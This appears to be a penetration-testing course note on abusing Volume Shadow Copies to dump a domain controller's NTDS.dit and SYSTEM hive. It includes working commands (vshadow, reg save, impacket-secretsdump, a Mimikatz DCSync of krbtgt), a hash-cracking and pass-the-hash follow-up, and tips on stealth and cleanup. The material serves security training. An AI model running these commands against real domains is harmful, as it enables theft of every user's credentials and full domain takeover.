
## 🧱 24.2.2 – Shadow Copies (VSS Abuse)

### 🧠 Overview
- Shadow Copy (Volume Shadow Service or VSS) is used to take **snapshots** of files/volumes.
- We can abuse it as **Domain Admins** to dump the **NTDS.dit** database and **SYSTEM hive**, then extract **NTLM hashes** and **Kerberos keys** offline.

---

## 🛠️ Steps: Dumping NTDS with vshadow

1. 🖥️ **Access DC as Domain Admin**
   ```
   User: jeffadmin
   Host: DC1.corp.com
   ```

2. 🔧 **Create a Shadow Copy**
   ```cmd
   vshadow.exe -nw -p C:
   ```

   ✅ Output:
   ```
   Shadow copy device name: \\?\GLOBALROOT\Device\HarddiskVolumeShadowCopy2
   ```

3. 📥 **Copy NTDS.dit from Shadow Copy**
   ```cmd
   copy \\?\GLOBALROOT\Device\HarddiskVolumeShadowCopy2\windows\ntds\ntds.dit c:\ntds.dit.bak
   ```

4. 📥 **Export SYSTEM Hive**
   ```cmd
   reg.exe save hklm\system c:\system.bak
   ```

5. 📤 **Transfer `.bak` files to Kali**

---

## 🧪 Extracting Hashes (Offline)

> Tool: `impacket-secretsdump`

```bash
impacket-secretsdump -ntds ntds.dit.bak -system system.bak LOCAL
```

✅ Output:
- NTLM hashes for all domain users
- Kerberos keys (AES256, AES128, DES)
- Example:
  ```
  jeffadmin:1106:...:e460605a9dbd55097c6cf77af2f89a03:::
  krbtgt:aes256-cts-hmac-sha1-96:<...>
  ```

---

## 💥 Next Steps

- Use `crackmapexec`, `pth-winexe`, or `evil-winrm` with dumped hashes
- Crack them with `hashcat` (mode 1000 for NTLM)
- Or use for **Pass-the-Hash**, **Kerberoasting**, etc.

---

## 🧠 Notes & Tips

- `vshadow.exe` is a signed binary (LOLBAS)
- Shadow Copies leave artifacts (may trigger EDR)
- Clean up after:
  ```
  del c:\ntds.dit.bak
  del c:\system.bak
  ```

---

## 🔁 Alternate Persistence

💡 Instead of Shadow Copy:
- Lateral to DC ➜ Use **Mimikatz DCSync**
- Less disk evidence
- Good for red-team stealth scenarios

```mimikatz
lsadump::dcsync /domain:corp.com /user:krbtgt
```

---

### 🧬 Summary

| Step | Action |
|------|--------|
| 🧍‍♂️ | Become Domain Admin |
| 📸 | Abuse `vshadow` to snapshot C:\ |
| 🧠 | Dump `ntds.dit` and `SYSTEM` |
| 💾 | Transfer to Kali |
| 🔓 | Extract creds with `secretsdump` |
| 🔑 | Crack or use hashes directly |

